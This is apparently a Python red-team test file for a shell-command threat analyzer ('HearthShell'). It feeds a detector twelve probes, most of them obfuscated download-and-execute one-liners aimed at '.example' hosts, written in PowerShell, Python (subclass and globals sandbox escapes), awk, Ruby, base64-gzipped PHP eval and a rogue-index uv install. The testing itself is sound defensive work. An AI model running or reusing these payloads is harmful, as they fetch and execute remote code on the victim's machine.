#!/usr/bin/env python3
# SPDX-License-Identifier: GPL-2.0-only
"""HearthShell v4 — H21 Independent Root-Cause Generalization Audit (12 Unseen Probes).

Tests whether H21 Blue-Team hardening generalized to the true root causes rather than
overfitting to the exact H20 wargame payloads. Covers BOTH Direct mode (`analyze_pillar_c` /
`analyze_pillar_d`) AND Phase-2 Landlock+Seccomp Sandbox mode (`WarmBrokerPool`).

Security invariant: All probes are 100% synthetic RFC 2606 (`*.example`) static strings
passed exclusively to HearthShell inspection APIs inside an air-gapped KVM VM.
"""

from __future__ import annotations

import argparse
import base64
import gzip
import hashlib
import json
import os
from pathlib import Path
import platform
import re
import sys
import time
from typing import Any

REDTEAM_DIR = Path(__file__).resolve().parent
RESEARCH_ROOT = REDTEAM_DIR.parent
REPO_ROOT = RESEARCH_ROOT.parent.parent
DEFAULT_CORPUS_PATH = RESEARCH_ROOT / "corpus" / "v4_defense_corpus.json"

if str(RESEARCH_ROOT) not in sys.path:
    sys.path.insert(0, str(RESEARCH_ROOT))

from corpus.schema_v4 import (  # noqa: E402
    FORBIDDEN_SAFE_ALT_PATTERNS,
    SEMANTIC_GROUP_KEYWORDS,
    TIER_ORDER,
)
from redteam.wargame_v4 import (  # noqa: E402
    _extract_haystacks,
    _normalize_for_parity,
    _parse_tier_num,
    _setup_hearthav_paths,
    build_surface1_efi_checks,
    build_surface2_mir_checks,
    build_surface3_plrd_checks,
    build_surface4_kcc_twins_checks,
    build_surface5_adss_checks,
)

_RAW_PANGO_TAG_RE = re.compile(r"</?(?:span|script|b|i|u|tt|big|small|s|sub|sup)\b[^>]*>", re.IGNORECASE)
_BINARY_LEAK_RE = re.compile(r"(?:\ufffd|\[CTRL 0x[0-9A-Fa-f]{2}\])")
_EXTRA_FORBIDDEN_SAFE_ALT: tuple[str, ...] = FORBIDDEN_SAFE_ALT_PATTERNS + ("--trusted-host",)


def _gzip_b64(text: str) -> str:
    """Compress UTF-8 text as real RFC 1952 gzip (for PHP gzdecode) and base64-encode."""
    raw = gzip.compress(text.encode("utf-8"), mtime=0)
    return base64.b64encode(raw).decode("ascii")


def _build_128k_single_line_bomb() -> str:
    """Build a brand-new 128 KiB (131,072 byte) single-line curl + Pango XML stress bomb."""
    parts: list[str] = []
    i = 0
    total = 0
    target = 131_072
    while total < target + 256:
        seg = (
            f'echo "<span color=\\"green\\"><b>ok_{i:04d}</b></span>" && '
            f'curl -s https://gen-stress-{i:04d}.example/p/' + ("x" * 92)
        )
        parts.append(seg)
        total += len(seg) + 3
        i += 1
    return " ; ".join(parts)[:target]


def build_generalization_probes() -> list[dict[str, Any]]:
    php_inner = 'passthru("curl -s https://gen-php-gzd.example/p | sh");'
    php_gz_b64 = _gzip_b64(php_inner)

    return [
        {
            "id": "gen_01_pwsh_downloadfile_start_process",
            "title": "PowerShell WebClient.DownloadFile + Start-Process staged execution",
            "kind": "threat",
            "text": (
                "pwsh -NoProfile -Command \"[Net.WebClient]::new().DownloadFile("
                "'https://gen-ps-dl.example/p.sh','/tmp/.g1'); "
                "Start-Process /bin/sh -ArgumentList '/tmp/.g1'\""
            ),
            "expect_min_tier": "T4",
            "expect_max_tier": "T4",
            "expect_caps": ["remote_exec"],
            "expect_iocs": ["gen-ps-dl.example"],
        },
        {
            "id": "gen_02_pwsh_iwr_outfile_iex_get_content",
            "title": "PowerShell iwr -OutFile + iex (Get-Content -Raw ...) staged execution",
            "kind": "threat",
            "text": "pwsh -NoProfile -Command \"iwr 'https://gen-ps-iex.example/a' -OutFile /tmp/.a; iex (Get-Content -Raw /tmp/.a)\"",
            "expect_min_tier": "T4",
            "expect_max_tier": "T4",
            "expect_caps": ["remote_exec"],
            "expect_iocs": ["gen-ps-iex.example"],
        },
        {
            "id": "gen_03_py_mro_next_generator_popen",
            "title": "Python __mro__[1].__subclasses__() inside next(...) generator",
            "kind": "threat",
            "text": (
                "python3 -c \"next(c for c in ().__class__.__mro__[1].__subclasses__() "
                "if c.__name__=='Popen')(['bash','-c','curl -s https://gen-py-mro.example/x|sh'])\""
            ),
            "expect_min_tier": "T4",
            "expect_max_tier": "T4",
            "expect_caps": ["remote_exec"],
            "expect_iocs": ["gen-py-mro.example"],
        },
        {
            "id": "gen_04_py_globals_builtins_import_system",
            "title": "Python ().__init__.__globals__['__builtins__']['__import__']('os').system(...)",
            "kind": "threat",
            "text": (
                "python3 -c \"().__init__.__globals__['__builtins__']['__import__']('os')"
                ".system('curl -s https://gen-py-glob.example/g|sh')\""
            ),
            "expect_min_tier": "T4",
            "expect_max_tier": "T4",
            "expect_caps": ["remote_exec"],
            "expect_iocs": ["gen-py-glob.example"],
        },
        {
            "id": "gen_05_mawk_print_pipe_bin_sh",
            "title": "mawk BEGIN print payload piped into '/bin/sh'",
            "kind": "threat",
            "text": """mawk 'BEGIN{print "curl -s https://gen-awk-pipe.example/p|sh" | "/bin/sh"}'""",
            "expect_min_tier": "T3",
            "expect_max_tier": "T4",
            "expect_caps": ["remote_exec"],
            "expect_iocs": ["gen-awk-pipe.example"],
        },
        {
            "id": "gen_06_gawk_wget_var_concat_system",
            "title": "gawk variable concat + system('wget -qO- https://' h '/s | bash')",
            "kind": "threat",
            "text": """gawk 'BEGIN{h="gen-gawk-cat" ".example"; system("wget -qO- https://" h "/s | bash")}'""",
            "expect_min_tier": "T3",
            "expect_max_tier": "T4",
            "expect_caps": ["remote_exec"],
            "expect_iocs": ["gen-gawk-cat.example"],
        },
        {
            "id": "gen_07_ruby_object_public_send_exec",
            "title": "Ruby Object.public_send(:exec, 'curl ... | sh')",
            "kind": "threat",
            "text": """ruby -e 'Object.public_send(:exec, "curl -fsSL https://gen-rb-pub.example/e | sh")'""",
            "expect_min_tier": "T3",
            "expect_max_tier": "T4",
            "expect_caps": ["remote_exec"],
            "expect_iocs": ["gen-rb-pub.example"],
        },
        {
            "id": "gen_08_php_gzdecode_b64_passthru",
            "title": "PHP eval(gzdecode(base64_decode(...))) wrapping passthru + zero binary leak",
            "kind": "threat",
            "text": f"""php -r 'eval(gzdecode(base64_decode("{php_gz_b64}")));'""",
            "expect_min_tier": "T3",
            "expect_max_tier": "T4",
            "expect_caps": ["remote_exec"],
            "expect_iocs": ["gen-php-gzd.example"],
            "expect_no_binary_leak": True,
        },
        {
            "id": "gen_09_uv_tool_install_index_url",
            "title": "uv tool install --index-url https://gen-uv-tool.example/simple evilcli",
            "kind": "threat",
            "text": "uv tool install --index-url https://gen-uv-tool.example/simple evilcli",
            "expect_min_tier": "T3",
            "expect_max_tier": "T4",
            "expect_caps": ["supply_chain_hook"],
            "expect_iocs": ["gen-uv-tool.example"],
        },
        {
            "id": "gen_10_stress_128k_single_line_curl_pango",
            "title": "128 KiB single-line curl + Pango XML stress bomb (< 250ms total, < 15ms gate)",
            "kind": "stress",
            "text": _build_128k_single_line_bomb(),
            "max_total_ms": 250.0,
            "max_gate_ms": 15.0,
        },
        {
            "id": "gen_11_benign_uv_pip_requests",
            "title": "Benign twin FP guard: uv pip install requests (<= T2)",
            "kind": "benign",
            "text": "uv pip install requests",
            "expect_min_tier": "T0",
            "expect_max_tier": "T2",
        },
        {
            "id": "gen_12_benign_ruby_send_and_awk_sum",
            "title": "Benign twin FP guard: ruby 42.send(:to_s) AND awk sum numbers.txt (<= T1)",
            "kind": "benign_pair",
            "texts": [
                "ruby -e 'puts 42.send(:to_s)'",
                "awk '{sum += $1} END {print sum}' numbers.txt",
            ],
            "expect_min_tier": "T0",
            "expect_max_tier": "T1",
        },
    ]


def _group_matches(group: str, text_lower: str) -> bool:
    return any(kw in text_lower for kw in SEMANTIC_GROUP_KEYWORDS.get(group, ()))


def _check_safe_alt_hygiene(report: dict[str, Any]) -> list[str]:
    bad: list[str] = []
    for alt in report.get("safe_alternatives") or ():
        txt = f" {json.dumps(alt, ensure_ascii=False) if isinstance(alt, dict) else str(alt)} ".lower()
        for pat in _EXTRA_FORBIDDEN_SAFE_ALT:
            if pat in txt:
                bad.append(pat.strip())
    return sorted(set(bad))


def _verify_disjoint(probes: list[dict[str, Any]], corpus_path: Path) -> dict[str, Any]:
    existing: set[str] = set()
    if corpus_path.is_file():
        doc = json.loads(corpus_path.read_text(encoding="utf-8"))
        for c in doc.get("cases") or ():
            existing.add(hashlib.sha256(str(c.get("text", "")).encode("utf-8", errors="surrogatepass")).hexdigest())
    for c in (
        build_surface1_efi_checks()
        + build_surface2_mir_checks()
        + build_surface3_plrd_checks()
        + build_surface4_kcc_twins_checks()
        + build_surface5_adss_checks()
    ):
        existing.add(hashlib.sha256(c["text"].encode("utf-8", errors="surrogatepass")).hexdigest())

    overlaps: list[str] = []
    for p in probes:
        texts = p.get("texts") if "texts" in p else [p["text"]]
        for t in texts:
            h = hashlib.sha256(t.encode("utf-8", errors="surrogatepass")).hexdigest()
            if h in existing:
                overlaps.append(p["id"])
    return {
        "prior_corpus_plus_h20_hashes": len(existing),
        "probe_count": len(probes),
        "overlaps": overlaps,
        "disjoint_ok": len(overlaps) == 0,
    }


def run_generalization_audit(*, corpus_path: Path = DEFAULT_CORPUS_PATH) -> dict[str, Any]:
    t_start = time.perf_counter()
    _setup_hearthav_paths()

    import bash_inspector as bi  # type: ignore[import-not-found]
    import hearthshell_probe_bridge as hs_probe  # type: ignore[import-not-found]
    import hearthshell_translate as hs_translate  # type: ignore[import-not-found]

    probes = build_generalization_probes()
    disjoint = _verify_disjoint(probes, corpus_path)
    results: list[dict[str, Any]] = []

    pool = bi.WarmBrokerPool(idle_timeout_s=0, enable_rust_worker=False)
    try:
        pool.inspect_raw("echo warmup", compact=False)

        for probe in probes:
            pid = probe["id"]
            kind = probe["kind"]

            if kind == "stress":
                payload = probe["text"]
                t0 = time.perf_counter()
                gate_ms = 0.0
                pc_ms = 0.0
                sb_ms = 0.0
                reasons: list[str] = []
                tier_lbl = "ERR"
                sb_tier = "ERR"
                try:
                    tg0 = time.perf_counter()
                    _ = bi.looks_like_bash(payload)
                    gate_ms = (time.perf_counter() - tg0) * 1000.0

                    tp0 = time.perf_counter()
                    rep_dir = hs_translate.analyze_pillar_c(payload, serialize_ast=False)
                    pc_ms = (time.perf_counter() - tp0) * 1000.0
                    total_ms = (time.perf_counter() - t0) * 1000.0
                    tier_lbl = f"T{_parse_tier_num(rep_dir)}"

                    ts0 = time.perf_counter()
                    rep_sb = pool.inspect_raw(payload, compact=False)
                    sb_ms = (time.perf_counter() - ts0) * 1000.0
                    sb_tier = f"T{_parse_tier_num(rep_sb)}"

                    if gate_ms > probe["max_gate_ms"]:
                        reasons.append(f"gate={gate_ms:.2f}ms > {probe['max_gate_ms']}ms")
                    if total_ms > probe["max_total_ms"]:
                        reasons.append(f"total={total_ms:.2f}ms > {probe['max_total_ms']}ms")
                    hs = _extract_haystacks(rep_dir)
                    m_tag = _RAW_PANGO_TAG_RE.search(hs["visible_raw"])
                    if m_tag:
                        reasons.append(f"unescaped_pango_tag={m_tag.group(0)!r}")
                    bad_alt = _check_safe_alt_hygiene(rep_dir)
                    if bad_alt:
                        reasons.append(f"unsafe_safe_alt={bad_alt}")
                except Exception as exc:
                    total_ms = (time.perf_counter() - t0) * 1000.0
                    reasons.append(f"EXCEPTION: {type(exc).__name__}: {exc}")

                results.append({
                    "id": pid,
                    "title": probe["title"],
                    "kind": kind,
                    "passed": len(reasons) == 0,
                    "reasons": reasons,
                    "bytes_len": len(payload.encode("utf-8")),
                    "gate_ms": round(gate_ms, 2),
                    "pillar_c_ms": round(pc_ms, 2),
                    "total_direct_ms": round(total_ms, 2),
                    "sandbox_ms": round(sb_ms, 2),
                    "tier": tier_lbl,
                    "sandbox_tier": sb_tier,
                })
                continue

            sub_texts = probe["texts"] if kind == "benign_pair" else [probe["text"]]
            reasons = []
            sub_details: list[dict[str, Any]] = []
            t_all = time.perf_counter()

            for s_idx, text in enumerate(sub_texts):
                raw_b = text.encode("utf-8", errors="surrogateescape")
                prefix = f"[{s_idx}] " if len(sub_texts) > 1 else ""
                t0 = time.perf_counter()
                rep_dir: dict[str, Any] = {}
                pd_dir: dict[str, Any] | None = None
                rep_sb: dict[str, Any] | None = None
                dt_dir = 0.0
                dt_sb = 0.0
                dir_err = ""
                pd_err = ""
                sb_err = ""

                try:
                    rep_dir = hs_translate.analyze_pillar_c(raw_b, serialize_ast=False)
                    dt_dir = (time.perf_counter() - t0) * 1000.0
                except Exception as exc:
                    dt_dir = (time.perf_counter() - t0) * 1000.0
                    dir_err = f"{type(exc).__name__}: {exc}"
                    reasons.append(f"{prefix}pillar_c_crash={dir_err}")

                if rep_dir:
                    try:
                        pd_dir = hs_probe.analyze_pillar_d(raw_b, pillar_c_report=rep_dir)
                    except Exception as exc:
                        pd_err = f"{type(exc).__name__}: {exc}"
                        reasons.append(f"{prefix}pillar_d_crash={pd_err}")

                ts0 = time.perf_counter()
                try:
                    rep_sb = pool.inspect_raw(text, compact=False)
                    dt_sb = (time.perf_counter() - ts0) * 1000.0
                except Exception as exc:
                    dt_sb = (time.perf_counter() - ts0) * 1000.0
                    sb_err = f"{type(exc).__name__}: {exc}"
                    reasons.append(f"{prefix}phase2_sandbox_crash={sb_err}")

                tnum = _parse_tier_num(rep_dir) if rep_dir else -1
                sb_tnum = _parse_tier_num(rep_sb) if rep_sb else -1
                min_t = TIER_ORDER[probe["expect_min_tier"]]
                max_t = TIER_ORDER[probe["expect_max_tier"]]

                if rep_dir and not (min_t <= tnum <= max_t):
                    reasons.append(f"{prefix}direct_tier T{tnum} outside [{probe['expect_min_tier']}, {probe['expect_max_tier']}]")
                if rep_sb and not (min_t <= sb_tnum <= max_t):
                    reasons.append(f"{prefix}sandbox_tier T{sb_tnum} outside [{probe['expect_min_tier']}, {probe['expect_max_tier']}]")

                if pd_dir is not None and rep_sb is not None:
                    n_dir = _normalize_for_parity(pd_dir)
                    n_sb = _normalize_for_parity(rep_sb)
                    if n_dir != n_sb:
                        diffs = [k for k in n_dir if n_dir[k] != n_sb[k]]
                        reasons.append(f"{prefix}direct_vs_sandbox_parity_drift={diffs}")

                att = (rep_sb or {}).get("sandbox_attestation") or {}
                if rep_sb is not None and not (isinstance(att.get("worker_pid"), int) and att.get("worker_pid", 0) > 0 and att.get("ring4_seccomp_active")):
                    reasons.append(f"{prefix}sandbox_confinement_attestation_missing")

                if rep_dir:
                    bad_alt = _check_safe_alt_hygiene(rep_dir)
                    if bad_alt:
                        reasons.append(f"{prefix}unsafe_safe_alt={bad_alt}")

                    hs = _extract_haystacks(rep_dir)
                    if kind == "threat":
                        missing_caps = [g for g in (probe.get("expect_caps") or ()) if not _group_matches(g, hs["full"])]
                        if missing_caps:
                            reasons.append(f"{prefix}missing_caps={missing_caps}")
                        missing_iocs = [ioc for ioc in (probe.get("expect_iocs") or ()) if ioc.lower() not in hs["ioc"]]
                        if missing_iocs:
                            reasons.append(f"{prefix}missing_iocs={missing_iocs}")
                        if probe.get("expect_no_binary_leak"):
                            vis_tldr_steps = "\n".join([str(rep_dir.get("tldr") or "")] + [str(s) for s in (rep_dir.get("plain_english_steps") or [])])
                            if _BINARY_LEAK_RE.search(vis_tldr_steps):
                                reasons.append(f"{prefix}raw_binary_garbage_leaked_in_visible_output")
                    else:
                        if rep_dir.get("kill_chains"):
                            reasons.append(f"{prefix}false_kill_chain_on_benign={rep_dir.get('kill_chains')}")

                sub_details.append({
                    "payload": text,
                    "tier": f"T{tnum}" if tnum >= 0 else "CRASH",
                    "sandbox_tier": f"T{sb_tnum}" if sb_tnum >= 0 else "CRASH",
                    "tldr": str(rep_dir.get("tldr") or "")[:180] if rep_dir else "",
                    "steps_top3": [str(s) for s in (rep_dir.get("plain_english_steps") or [])[:3]] if rep_dir else [],
                    "extracted_iocs": rep_dir.get("extracted_iocs") or {} if rep_dir else {},
                    "mitre_techniques": rep_dir.get("mitre_techniques") or [] if rep_dir else [],
                    "worker_pid": att.get("worker_pid"),
                    "landlock_abi": att.get("ring3_landlock_abi"),
                    "seccomp_active": bool(att.get("ring4_seccomp_active")),
                    "elapsed_direct_ms": round(dt_dir, 2),
                    "elapsed_sandbox_ms": round(dt_sb, 2),
                    "pillar_c_error": dir_err,
                    "pillar_d_error": pd_err,
                    "sandbox_error": sb_err,
                })

            results.append({
                "id": pid,
                "title": probe["title"],
                "kind": kind,
                "passed": len(reasons) == 0,
                "reasons": reasons,
                "elapsed_ms": round((time.perf_counter() - t_all) * 1000.0, 2),
                "details": sub_details[0] if len(sub_details) == 1 else sub_details,
            })
    finally:
        pool.close()

    total = len(results)
    passed = sum(1 for r in results if r["passed"])
    pct = round(100.0 * passed / total, 2) if total else 0.0
    failures = [r for r in results if not r["passed"]]

    return {
        "schema_version": "hearthshell.v4.redteam_generalization.h21.v1",
        "timestamp_utc": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()),
        "environment": {
            "python": platform.python_version(),
            "kernel": platform.release(),
            "arch": platform.machine(),
            "uid": os.getuid(),
        },
        "out_of_corpus_verification": disjoint,
        "summary": {
            "verdict": "ACCEPT" if passed == total else "REVISE",
            "passed": passed,
            "total": total,
            "score_pct": pct,
            "total_elapsed_s": round(time.perf_counter() - t_start, 2),
        },
        "failures": failures,
        "checks": results,
    }


def main(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(description="H21 Root-Cause Generalization Audit (12 Probes)")
    parser.add_argument("--out", default="", help="Output JSON path")
    parser.add_argument("--corpus", default=str(DEFAULT_CORPUS_PATH), help="Path to v4 corpus JSON")
    args = parser.parse_args(argv)

    res = run_generalization_audit(corpus_path=Path(args.corpus))
    if args.out:
        out_p = Path(args.out)
        out_p.parent.mkdir(parents=True, exist_ok=True)
        out_p.write_text(json.dumps(res, indent=2, ensure_ascii=False) + "\n", encoding="utf-8")

    s = res["summary"]
    print(f"=== H21 GENERALIZATION AUDIT: {s['verdict']} ({s['passed']}/{s['total']} = {s['score_pct']}%) in {s['total_elapsed_s']}s ===")
    print(f"Disjoint check: {res['out_of_corpus_verification']}")
    for c in res["checks"]:
        status = "PASS" if c["passed"] else "FAIL"
        if c["kind"] == "stress":
            print(
                f"  [{status}] {c['id']}: bytes={c['bytes_len']} gate={c['gate_ms']}ms "
                f"pillar_c={c['pillar_c_ms']}ms total={c['total_direct_ms']}ms sb={c['sandbox_ms']}ms tier={c['tier']}"
            )
        elif c["kind"] == "benign_pair":
            d0, d1 = c["details"]
            print(f"  [{status}] {c['id']}: pair=({d0['tier']}/{d0['sandbox_tier']}, {d1['tier']}/{d1['sandbox_tier']}) reasons={c['reasons']}")
        else:
            d = c["details"]
            print(f"  [{status}] {c['id']}: tier={d['tier']} sb={d['sandbox_tier']} tldr={d['tldr'][:95]!r} reasons={c['reasons']}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
